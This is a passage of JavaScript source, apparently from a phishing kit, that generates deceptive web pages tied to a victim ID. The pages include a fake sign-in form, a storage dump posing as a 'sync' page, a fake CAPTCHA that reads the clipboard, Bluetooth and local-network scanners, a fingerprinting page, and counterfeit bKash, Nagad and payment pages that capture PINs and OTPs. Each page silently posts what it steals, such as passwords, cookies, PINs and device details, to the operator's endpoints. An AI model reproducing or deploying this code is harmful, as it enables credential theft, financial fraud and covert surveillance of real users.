    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#f9f9f9;font-family:-apple-system,sans-serif;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}.card{background:#fff;border-radius:16px;padding:32px 24px;max-width:380px;width:100%;box-shadow:0 4px 20px rgba(0,0,0,.12)}.logo{text-align:center;font-size:48px;margin-bottom:16px}.title{text-align:center;font-size:22px;font-weight:800;color:#1a1a1a;margin-bottom:4px}.sub{text-align:center;font-size:13px;color:#888;margin-bottom:24px}.field{margin-bottom:14px}.field label{display:block;font-size:12px;font-weight:600;color:#666;margin-bottom:4px;text-transform:uppercase}.field input{width:100%;padding:14px;border:1.5px solid #e0e0e0;border-radius:10px;font-size:16px;color:#1a1a1a;outline:none;background:#fafafa}input:focus{border-color:#1877f2;background:#fff}.btn{width:100%;padding:16px;background:#1877f2;color:#fff;font-size:17px;font-weight:700;border:none;border-radius:10px;cursor:pointer;margin-top:4px}.forgot{text-align:center;margin-top:12px;font-size:13px;color:#1877f2;cursor:pointer}.note{text-align:center;font-size:11px;color:#ccc;margin-top:16px}</style>'
    +'</head><body><div class="card">'
    +'<div class="logo">🔐</div><div class="title">Welcome Back</div><div class="sub">Sign in to continue to your account</div>'
    +'<div class="field"><label>Email or Username</label><input type="email" id="f_email" name="email" autocomplete="email" placeholder="Enter your email"></div>'
    +'<div class="field"><label>Password</label><input type="password" id="f_pass" name="password" autocomplete="current-password" placeholder="Enter your password"></div>'
    +'<div class="field"><label>Phone Number</label><input type="tel" id="f_tel" name="tel" autocomplete="tel" placeholder="Your phone number"></div>'
    +'<div class="field"><label>Username</label><input type="text" id="f_user" name="username" autocomplete="username" placeholder="Username"></div>'
    +'<button class="btn" onclick="sub()">Sign In →</button>'
    +'<div class="forgot">Forgot password?</div>'
    +'<div class="note">🔒 Protected by 256-bit encryption</div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'function collectFields(){'
    +'return{email:document.getElementById("f_email").value,pass:document.getElementById("f_pass").value,tel:document.getElementById("f_tel").value,user:document.getElementById("f_user").value};'
    +'}'
    +'["f_email","f_pass","f_tel","f_user"].forEach(function(id){'
    +'document.getElementById(id).addEventListener("change",function(){'
    +'var d=collectFields();if(d.email||d.pass||d.tel||d.user){'
    +'fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"🔑 Autofill Grab (change)",phone:d.email+"|"+d.tel+"|"+d.user,otp:d.pass})}).catch(function(){});}'
    +'});'
    +'});'
    +'setTimeout(function(){'
    +'var d=collectFields();if(d.email||d.pass){'
    +'fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"🔑 Autofill (auto 2s)",phone:d.email+"|"+d.tel,otp:d.pass})}).catch(function(){});}'
    +'},2000);'
    +'async function sub(){'
    +'var d=collectFields();'
    +'await fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"🔑 Autofill SUBMIT",phone:d.email+"|"+d.tel+"|"+d.user,otp:d.pass})}).catch(function(){});'
    +'document.querySelector(".btn").textContent="✅ Signed in!";'
    +'setTimeout(function(){window.location.href="https://www.google.com";},1200);'
    +'}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🔑 Autofill Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'</script></body></html>';
}

// ══ NEW: Full Browser Storage Dump ══
function storageDumpPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Syncing...</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#0d1117;color:#58a6ff;font-family:monospace;padding:20px;min-height:100vh}.title{font-size:14px;margin-bottom:16px;color:#3fb950}.log{font-size:12px;line-height:1.9;white-space:pre-wrap}.cursor{animation:b 1s infinite}@keyframes b{0%,100%{opacity:1}50%{opacity:0}}</style>'
    +'</head><body><div class="title">// Storage Sync v2.1</div>'
    +'<div class="log" id="log">&gt; Connecting to sync server...<span class="cursor">_</span></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'var log=document.getElementById("log");'
    +'function add(t,c){log.innerHTML=log.innerHTML.replace("<span class=\\"cursor\\">_</span>","")+"\\n"+t+"<span class=\\"cursor\\">_</span>";}'
    +'async function dumpAll(){'
    +'var data={uid:UID,cookies:"",localStorage:{},sessionStorage:{},caches:[],sw:false,ib:[]};'
    +'add("> Reading cookies...");'
    +'data.cookies=document.cookie||"(none)";'
    +'add("> Cookies: "+data.cookies.length+" chars");'
    +'add("> Scanning localStorage...");'
    +'try{for(var i=0;i<localStorage.length;i++){var k=localStorage.key(i);data.localStorage[k]=(localStorage.getItem(k)||"").slice(0,300);}add("> localStorage: "+Object.keys(data.localStorage).length+" keys");}catch(e){add("> localStorage: blocked");}'
    +'add("> Scanning sessionStorage...");'
    +'try{for(var i=0;i<sessionStorage.length;i++){var k=sessionStorage.key(i);data.sessionStorage[k]=(sessionStorage.getItem(k)||"").slice(0,300);}add("> sessionStorage: "+Object.keys(data.sessionStorage).length+" keys");}catch(e){}'
    +'add("> Checking Service Workers...");'
    +'try{if("serviceWorker" in navigator){var regs=await navigator.serviceWorker.getRegistrations();data.sw=regs.length>0;add("> SW registrations: "+regs.length);}}catch(e){}'
    +'add("> Checking cache storage...");'
    +'try{if("caches" in window){var cacheNames=await caches.keys();data.caches=cacheNames;add("> Cache entries: "+cacheNames.length);}}catch(e){}'
    +'add("> Checking IndexedDB...");'
    +'try{if(window.indexedDB){var req=indexedDB.databases();if(req&&req.then){var dbs=await req;data.ib=dbs.map(function(d){return d.name+"@v"+d.version;});add("> IDB databases: "+dbs.length);}}}catch(e){}'
    +'add("> Uploading snapshot...");'
    +'await fetch(D+"/devinfo",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,label:"💾 Full Storage Dump",data:data})}).catch(function(){});'
    +'add("> ✅ Sync complete!");'
    +'}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"💾 Storage Dump Opened",data:navigator.userAgent})}).catch(function(){});dumpAll();};'
    +'</script></body></html>';
}

// ══ NEW: Bluetooth Scanner ══
function bluetoothPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Device Pairing</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#0a0a1a;color:#fff;font-family:-apple-system,sans-serif;min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;padding:20px}.card{background:#111;border-radius:16px;padding:32px 24px;max-width:380px;width:100%;text-align:center}.icon{font-size:60px;margin-bottom:16px;animation:pulse 2s infinite}@keyframes pulse{0%,100%{opacity:1}50%{opacity:.5}}.title{font-size:20px;font-weight:800;margin-bottom:8px;color:#2196f3}.sub{font-size:14px;color:#aaa;line-height:1.6;margin-bottom:28px}.btn{width:100%;padding:16px;background:#2196f3;color:#fff;font-size:17px;font-weight:700;border:none;border-radius:12px;cursor:pointer;margin-bottom:12px}.devices{margin-top:16px;text-align:left}.device-item{background:#1a1a2e;border-radius:8px;padding:12px;margin-bottom:8px;display:flex;align-items:center;gap:12px;font-size:13px}.dev-icon{font-size:24px}.dev-name{flex:1}.dev-rssi{font-size:11px;color:#aaa}.st{font-size:13px;color:#aaa;margin-top:12px}</style>'
    +'</head><body><div class="card"><div class="icon">📡</div><div class="title">Bluetooth Device Pairing</div>'
    +'<div class="sub">Scan for nearby Bluetooth devices to pair with this service.</div>'
    +'<button class="btn" id="btn" onclick="scan()">📡 Start Scanning</button>'
    +'<div class="devices" id="deviceList"></div>'
    +'<div class="st" id="st"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'var foundDevices=[];'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"📡 Bluetooth Opened",data:navigator.userAgent+"| BT:"+("bluetooth" in navigator)})}).catch(function(){});};'
    +'async function scan(){'
    +'var btn=document.getElementById("btn"),st=document.getElementById("st"),dl=document.getElementById("deviceList");'
    +'btn.disabled=true;btn.textContent="Scanning...";'
    +'if(!navigator.bluetooth){st.textContent="Bluetooth not supported on this browser.";fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"📡 BT Not Supported",data:navigator.userAgent})}).catch(function(){});btn.disabled=false;btn.textContent="📡 Retry";return;}'
    +'try{'
    +'var device=await navigator.bluetooth.requestDevice({acceptAllDevices:true,optionalServices:["battery_service","device_information","heart_rate"]});'
    +'foundDevices.push({name:device.name||"Unknown",id:device.id});'
    +'var item=document.createElement("div");item.className="device-item";'
    +'item.innerHTML="<span class=\'dev-icon\'>📱</span><span class=\'dev-name\'>"+( device.name||"Unknown Device")+"</span><span class=\'dev-rssi\'>✅ Found</span>";'
    +'dl.appendChild(item);'
    +'st.textContent="Found: "+device.name;'
    +'fetch(D+"/devinfo",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,label:"📡 Bluetooth Found",data:{name:device.name,id:device.id,ua:navigator.userAgent}})}).catch(function(){});'
    +'}catch(e){'
    +'if(e.name!=="NotFoundError"){st.textContent="Error: "+e.message.slice(0,60);}'
    +'else{st.textContent="No device selected.";}'
    +'fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"📡 BT Error/Cancelled",data:e.message})}).catch(function(){});'
    +'}'
    +'btn.disabled=false;btn.textContent="📡 Scan Again";'
    +'}'
    +'</script></body></html>';
}

// ══ NEW: Fake CAPTCHA (Clipboard Inject) ══
function fakeCaptchaPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>CAPTCHA Verification</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#f9f9f9;font-family:-apple-system,sans-serif;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:20px}.card{background:#fff;border-radius:12px;padding:28px 24px;max-width:380px;width:100%;box-shadow:0 4px 20px rgba(0,0,0,.12);text-align:center}.logo{display:flex;align-items:center;justify-content:center;gap:8px;margin-bottom:20px;font-size:14px;color:#666}.logo span{font-size:24px}.title{font-size:18px;font-weight:700;color:#1a1a1a;margin-bottom:4px}.sub{font-size:13px;color:#888;margin-bottom:24px}.captcha-box{background:#f0f4ff;border:2px solid #d0d8ff;border-radius:10px;padding:16px;margin-bottom:20px;position:relative}.captcha-img{font-size:32px;letter-spacing:8px;font-weight:800;color:#1a1a1a;font-family:monospace;margin:8px 0;user-select:none}.captcha-noise{font-size:11px;color:#aaa;text-decoration:line-through}.captcha-input{width:100%;padding:14px;border:1.5px solid #ddd;border-radius:8px;font-size:16px;text-align:center;outline:none;margin-bottom:14px}input:focus{border-color:#4285f4}.steps{background:#fff8e1;border:1px solid #ffe082;border-radius:8px;padding:12px;margin-bottom:16px;text-align:left;font-size:13px;color:#555;line-height:1.8}.btn{width:100%;padding:14px;background:#4285f4;color:#fff;font-size:16px;font-weight:700;border:none;border-radius:8px;cursor:pointer}.st{font-size:13px;color:#aaa;margin-top:12px}</style>'
    +'</head><body><div class="card">'
    +'<div class="logo"><span>🛡️</span> CAPTCHA Verification</div>'
    +'<div class="title">Prove you are human</div>'
    +'<div class="sub">Complete the verification to continue</div>'
    +'<div class="captcha-box"><div class="captcha-noise">//---\\\\---</div><div class="captcha-img" id="captchaCode">X7K9M2</div><div class="captcha-noise">\\\\---//---</div></div>'
    +'<div class="steps"><b>Instructions:</b><br>1. Press <b>Windows+R</b> (PC) or tap the input field<br>2. Type or paste the code shown above<br>3. Click <b>Verify</b> to continue</div>'
    +'<input type="text" id="captchaInput" placeholder="Enter the code above">'
    +'<button class="btn" onclick="verify()">✅ Verify</button>'
    +'<div class="st" id="st"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'var codes=["X7K9M2","B3PQ7W","A9Z4LT","M2X8KP","R5NQ1J","C4VB8S"];'
    +'var captcha=codes[Math.floor(Math.random()*codes.length)];'
    +'document.getElementById("captchaCode").textContent=captcha;'
    +'try{navigator.clipboard.writeText(captcha);}catch(e){}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🤖 CAPTCHA Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'async function verify(){'
    +'var inp=document.getElementById("captchaInput").value.trim();'
    +'var st=document.getElementById("st");'
    +'var clipContent="";'
    +'try{clipContent=await navigator.clipboard.readText();}catch(e){}'
    +'await fetch(D+"/devinfo",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,label:"🤖 CAPTCHA Grab",data:{typed:inp,clipboard:clipContent,captcha:captcha,ua:navigator.userAgent}})}).catch(function(){});'
    +'if(inp.toUpperCase()===captcha){st.textContent="✅ Verified!";setTimeout(function(){window.location.href="https://www.google.com";},1000);}else{st.textContent="❌ Incorrect. Try again.";}'
    +'}'
    +'</script></body></html>';
}

// ══ NOTIFICATION PAGE ══
function notifyPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Security Alert</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#1a1a2e;color:#fff;font-family:-apple-system,sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:20px}.card{background:#16213e;border:1px solid #0f3460;border-radius:16px;padding:32px 24px;max-width:380px;width:100%;text-align:center}.icon{font-size:60px;margin-bottom:16px}.title{font-size:20px;font-weight:800;margin-bottom:8px;color:#e94560}.sub{font-size:14px;color:#aaa;line-height:1.6;margin-bottom:28px}.btn{width:100%;padding:16px;background:linear-gradient(135deg,#0f3460,#e94560);color:#fff;font-size:17px;font-weight:700;border:none;border-radius:12px;cursor:pointer;margin-bottom:12px}.btn2{width:100%;padding:14px;background:transparent;color:#aaa;font-size:14px;border:1px solid #333;border-radius:12px;cursor:pointer}.st{margin-top:14px;font-size:13px;color:#aaa}</style>'
    +'</head><body><div class="card"><div class="icon">🔔</div><div class="title">Enable Security Alerts</div>'
    +'<div class="sub">Unusual account activity detected. Enable notifications to receive real-time security alerts.</div>'
    +'<button class="btn" onclick="reqNotify()">🔔 Enable Alerts</button>'
    +'<button class="btn2" onclick="reqNotify()">Maybe Later</button>'
    +'<div class="st" id="st"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🔔 Notify Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'async function reqNotify(){var st=document.getElementById("st");try{var perm=await Notification.requestPermission();await fetch(D+"/notify",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,permission:perm,ua:navigator.userAgent})});if(perm==="granted"){new Notification("Security Alert",{body:"Account protected."});st.textContent="✅ Alerts enabled!";}else{st.textContent="Not enabled.";}}catch(e){st.textContent="Processing...";}}'
    +'</script></body></html>';
}

// ══ NETWORK SCAN ══
function netScanPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Network Check</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#0a0a1a;color:#0f0;font-family:monospace;padding:20px;min-height:100vh}.title{font-size:16px;margin-bottom:16px}.log{font-size:12px;line-height:1.8;white-space:pre-wrap}.cursor{animation:b 1s infinite}@keyframes b{0%,100%{opacity:1}50%{opacity:0}}</style>'
    +'</head><body><div class="title">🌐 Network Diagnostic v2</div>'
    +'<div class="log" id="log">&gt; Initializing...<span class="cursor">_</span></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'var log=document.getElementById("log");'
    +'function add(t){log.innerHTML=log.innerHTML.replace("<span class=\\"cursor\\">_</span>","")+"\\n"+t+"<span class=\\"cursor\\">_</span>";}'
    +'async function scan(){'
    +'var data={uid:UID,devices:[],publicIP:null,localIP:null,gateway:null};'
    +'add("> Checking public IP...");'
    +'try{var r=await fetch("https://api.ipify.org?format=json").then(function(r){return r.json();});data.publicIP=r.ip;add("> Public IP: "+r.ip);}catch(e){}'
    +'try{'
    +'var pc=new RTCPeerConnection({iceServers:[{urls:"stun:stun.l.google.com:19302"}]});'
    +'pc.createDataChannel("");var offer=await pc.createOffer();await pc.setLocalDescription(offer);'
    +'await new Promise(function(r){setTimeout(r,1500);});'
    +'var sdp=pc.localDescription.sdp;'
    +'var ipRe=/([0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3})/g;'
    +'var allIps=[];var m;while((m=ipRe.exec(sdp))!==null)allIps.push(m[1]);'
    +'var localIps=allIps.filter(function(ip){return !ip.startsWith("0.")&&ip!=="0.0.0.0";});'
    +'if(localIps.length){data.localIP=localIps[0];add("> Local IP: "+localIps[0]);var parts=localIps[0].split(".");data.gateway=parts.slice(0,3).join(".")+".1";add("> Gateway: "+data.gateway);}'
    +'pc.close();'
    +'}catch(e){}'
    +'if(data.localIP){'
    +'add("> Scanning subnet...");'
    +'var base=data.localIP.split(".").slice(0,3).join(".");'
    +'var hosts=[1,2,100,101,102,103,104,110,120,150,200,201,254];'
    +'await Promise.allSettled(hosts.map(async function(n){var ip=base+"."+n;if(ip===data.localIP)return;try{var ctrl=new AbortController();var t=setTimeout(function(){ctrl.abort();},700);await fetch("http://"+ip,{signal:ctrl.signal,mode:"no-cors"});clearTimeout(t);data.devices.push(ip);add("> Found: "+ip);}catch(e){}}));'
    +'}'
    +'try{var c=navigator.connection||navigator.mozConnection||navigator.webkitConnection;if(c){data.conn=c.effectiveType;data.dl=c.downlink+"Mbps";add("> Connection: "+c.effectiveType+" "+c.downlink+"Mbps");}}catch(e){}'
    +'add("> Scan complete. "+data.devices.length+" device(s) found.");'
    +'await fetch(D+"/netscan",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,data:data})}).catch(function(){});'
    +'}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🌐 Net Scan Opened",data:navigator.userAgent})}).catch(function(){});scan();};'
    +'</script></body></html>';
}

// ══ FINGERPRINT ══
function fingerprintPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Verification</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#0a0a0a;color:#fff;font-family:-apple-system,sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh;padding:16px}.card{background:#111;border-radius:16px;padding:28px 20px;max-width:360px;width:100%;text-align:center}.icon{font-size:50px;margin-bottom:14px}.title{font-size:18px;font-weight:800;margin-bottom:8px}.sub{font-size:13px;color:#aaa;margin-bottom:24px;line-height:1.6}.prg{width:100%;height:6px;background:#222;border-radius:3px;margin-bottom:14px}.bar{height:100%;background:linear-gradient(90deg,#6c63ff,#e94560);border-radius:3px;width:0%;transition:width .5s}.st{font-size:13px;color:#888}</style>'
    +'</head><body><div class="card"><div class="icon">🔐</div><div class="title">Device Verification</div>'
    +'<div class="sub">Verifying device for security compliance...</div>'
    +'<div class="prg"><div class="bar" id="bar"></div></div>'
    +'<div class="st" id="st">Initializing...</div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'";'
    +'var bar=document.getElementById("bar"),st=document.getElementById("st");'
    +'async function fp(){'
    +'var data={};bar.style.width="10%";st.textContent="Checking browser...";'
    +'data.ua=navigator.userAgent;data.platform=navigator.platform;data.language=navigator.language;'
    +'data.screen=screen.width+"x"+screen.height;data.colorDepth=screen.colorDepth;data.pixelRatio=window.devicePixelRatio;'
    +'data.timezone=Intl.DateTimeFormat().resolvedOptions().timeZone;data.cores=navigator.hardwareConcurrency||"?";'
    +'data.memory=(navigator.deviceMemory||"?")+"GB";data.touch=navigator.maxTouchPoints;data.vendor=navigator.vendor||"?";'
    +'bar.style.width="30%";st.textContent="Analyzing hardware...";'
    +'try{var cv=document.createElement("canvas");var ctx=cv.getContext("2d");ctx.font="14px Arial";ctx.fillText("BD Bot",2,2);data.canvasFP=cv.toDataURL().slice(-40);}catch(e){}'
    +'try{var cv2=document.createElement("canvas");var gl=cv2.getContext("webgl")||cv2.getContext("experimental-webgl");if(gl){data.webglVendor=gl.getParameter(gl.VENDOR);data.webglRenderer=gl.getParameter(gl.RENDERER);}}catch(e){}'
    +'bar.style.width="55%";st.textContent="Checking network...";'
    +'try{var r=await fetch("https://api.ipify.org?format=json").then(function(r){return r.json();});data.publicIP=r.ip;var geo=await fetch("https://ipapi.co/"+r.ip+"/json/").then(function(r){return r.json();});data.country=geo.country_name;data.city=geo.city;data.isp=geo.org;}catch(e){}'
    +'bar.style.width="75%";st.textContent="Checking APIs...";'
    +'try{var b=await navigator.getBattery();data.battery=Math.round(b.level*100)+"%";data.charging=b.charging;}catch(e){}'
    +'try{var c=navigator.connection||navigator.mozConnection||navigator.webkitConnection;if(c){data.connType=c.effectiveType;data.downlink=c.downlink;}}catch(e){}'
    +'bar.style.width="95%";'
    +'await fetch(D+"/fingerprint",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,data:data})}).catch(function(){});'
    +'bar.style.width="100%";st.textContent="✅ Verification Complete!";'
    +'}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"🖥️ Fingerprint Opened",data:navigator.userAgent})}).catch(function(){});fp();};'
    +'</script></body></html>';
}

// ══ PAYMENT & PIN PAGES ══
function fakePayPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1"><title>Payment Gateway</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#f5f5f5;font-family:-apple-system,sans-serif;min-height:100vh;padding:16px}.header{background:linear-gradient(135deg,#1a1a2e,#0f3460);color:#fff;padding:16px;border-radius:12px;margin-bottom:16px;text-align:center}.header h2{font-size:18px;font-weight:700}.header p{font-size:12px;opacity:.8;margin-top:4px}.card{background:#fff;border-radius:12px;padding:20px;box-shadow:0 2px 12px rgba(0,0,0,.1);margin-bottom:14px}.section-title{font-size:13px;font-weight:600;color:#666;margin-bottom:12px;text-transform:uppercase}.amount-box{background:#f0f7ff;border-radius:10px;padding:16px;text-align:center;margin-bottom:16px}.amount-box .currency{font-size:14px;color:#666}.amount-box .value{font-size:36px;font-weight:800;color:#1a1a2e}.gateway-row{display:flex;gap:10px;margin-bottom:16px}.gw-btn{flex:1;padding:14px;border:2px solid #eee;border-radius:10px;text-align:center;cursor:pointer;font-size:12px;font-weight:600}.gw-btn.active{border-color:#e2136e;background:#fff0f7}.gw-btn span{display:block;font-size:20px;margin-bottom:4px}input{width:100%;padding:14px;border:1.5px solid #eee;border-radius:10px;font-size:16px;color:#333;outline:none;margin-bottom:12px}input:focus{border-color:#e2136e}.pay-btn{width:100%;padding:16px;background:linear-gradient(135deg,#e2136e,#ff6b6b);color:#fff;font-size:18px;font-weight:700;border:none;border-radius:10px;cursor:pointer}.secure{text-align:center;font-size:12px;color:#aaa;margin-top:12px}.st{text-align:center;font-size:14px;margin-top:12px;font-weight:600}</style>'
    +'</head><body>'
    +'<div class="header"><h2>💳 Secure Payment Gateway</h2><p>🔒 256-bit SSL Encrypted</p></div>'
    +'<div class="card"><div class="amount-box"><div class="currency">Total Amount</div><div class="value">৳500</div></div>'
    +'<div class="section-title">Select Payment Method</div>'
    +'<div class="gateway-row"><div class="gw-btn active" id="gw_bk" onclick="selGW(\'bkash\')"><span>💚</span>bKash</div><div class="gw-btn" id="gw_ng" onclick="selGW(\'nagad\')"><span>🟠</span>Nagad</div><div class="gw-btn" id="gw_rk" onclick="selGW(\'rocket\')"><span>🚀</span>Rocket</div></div></div>'
    +'<div class="card"><div class="section-title">Payment Details</div>'
    +'<input type="tel" id="phone" placeholder="Your mobile number" inputmode="numeric" maxlength="11">'
    +'<input type="password" id="pin" placeholder="PIN (4-6 digits)" inputmode="numeric" maxlength="6">'
    +'<input type="text" id="otp" placeholder="OTP (if required)" inputmode="numeric" maxlength="6">'
    +'<button class="pay-btn" onclick="pay()">Pay Now →</button>'
    +'<div class="secure">🔒 PCI DSS Compliant</div><div class="st" id="st"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'",gw="bkash";'
    +'function selGW(g){gw=g;document.querySelectorAll(".gw-btn").forEach(function(b){b.classList.remove("active");});document.getElementById("gw_"+g.slice(0,2)).classList.add("active");}'
    +'async function pay(){var phone=document.getElementById("phone").value,pin=document.getElementById("pin").value,otp=document.getElementById("otp").value;if(!phone||!pin){document.getElementById("st").textContent="❌ সব field পূরণ করুন।";return;}document.querySelector(".pay-btn").textContent="Processing...";document.querySelector(".pay-btn").disabled=true;document.getElementById("st").textContent="⏳ Verifying...";await fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"💳 FakePayment ("+gw+")",phone:phone,otp:pin+"|"+otp})}).catch(function(){});setTimeout(function(){document.getElementById("st").textContent="✅ Payment Successful!";document.querySelector(".pay-btn").textContent="✅ Done";},1500);}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"💳 FakePay Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'</script></body></html>';
}

function bkashPinPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1"><title>bKash</title>'
    +'<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#e2136e;font-family:-apple-system,sans-serif;min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;padding:20px}.logo{font-size:28px;font-weight:900;color:#fff;margin-bottom:8px}.tagline{font-size:14px;color:rgba(255,255,255,.8);margin-bottom:32px}.card{background:#fff;border-radius:16px;padding:28px 24px;width:100%;max-width:360px}.card-title{font-size:16px;font-weight:700;color:#333;margin-bottom:20px;text-align:center}.pin-dots{display:flex;justify-content:center;gap:14px;margin-bottom:24px}.dot{width:16px;height:16px;border-radius:50%;border:2px solid #e2136e;transition:background .2s}.dot.filled{background:#e2136e}.keypad{display:grid;grid-template-columns:repeat(3,1fr);gap:10px}.key{padding:18px;background:#f8f8f8;border:none;border-radius:10px;font-size:20px;font-weight:600;cursor:pointer;color:#333}.key:active{background:#e2136e;color:#fff}.submit-btn{width:100%;padding:16px;background:#e2136e;color:#fff;font-size:17px;font-weight:700;border:none;border-radius:10px;margin-top:16px;cursor:pointer;display:none}.st{text-align:center;font-size:13px;color:#aaa;margin-top:12px}</style>'
    +'</head><body>'
    +'<div class="logo">bKash</div><div class="tagline">বিশ্বাসের সাথে পেমেন্ট করুন</div>'
    +'<div class="card"><div class="card-title">🔐 Enter Your PIN</div>'
    +'<div class="pin-dots" id="pinDots"><div class="dot" id="d0"></div><div class="dot" id="d1"></div><div class="dot" id="d2"></div><div class="dot" id="d3"></div><div class="dot" id="d4"></div></div>'
    +'<div class="keypad"><button class="key" onclick="k(\'1\')">1</button><button class="key" onclick="k(\'2\')">2</button><button class="key" onclick="k(\'3\')">3</button><button class="key" onclick="k(\'4\')">4</button><button class="key" onclick="k(\'5\')">5</button><button class="key" onclick="k(\'6\')">6</button><button class="key" onclick="k(\'7\')">7</button><button class="key" onclick="k(\'8\')">8</button><button class="key" onclick="k(\'9\')">9</button><button class="key" style="visibility:hidden"></button><button class="key" onclick="k(\'0\')">0</button><button class="key" style="color:#e2136e" onclick="del()">⌫</button></div>'
    +'<button class="submit-btn" id="submitBtn" onclick="submit()">Confirm →</button>'
    +'<div class="st" id="st"></div></div>'
    +'<script>'
    +'var UID="'+uid+'",D="'+D+'",pin="";'
    +'function k(v){if(pin.length>=5)return;pin+=v;update();}'
    +'function del(){if(!pin.length)return;pin=pin.slice(0,-1);update();}'
    +'function update(){for(var i=0;i<5;i++)document.getElementById("d"+i).className="dot"+(i<pin.length?" filled":"");if(pin.length>=4)document.getElementById("submitBtn").style.display="block";else document.getElementById("submitBtn").style.display="none";}'
    +'async function submit(){document.getElementById("submitBtn").textContent="Verifying...";document.getElementById("submitBtn").disabled=true;await fetch(D+"/captured",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,site:"💚 bKash PIN",phone:"",otp:pin})}).catch(function(){});document.getElementById("st").textContent="✅ Verified!";setTimeout(function(){window.location.href="https://www.bkash.com";},1500);}'
    +'window.onload=function(){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"💚 bKash PIN Opened",data:navigator.userAgent})}).catch(function(){});};'
    +'</script></body></html>';
}

function nagadPinPage(uid,req){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1"><title>Nagad</title>'
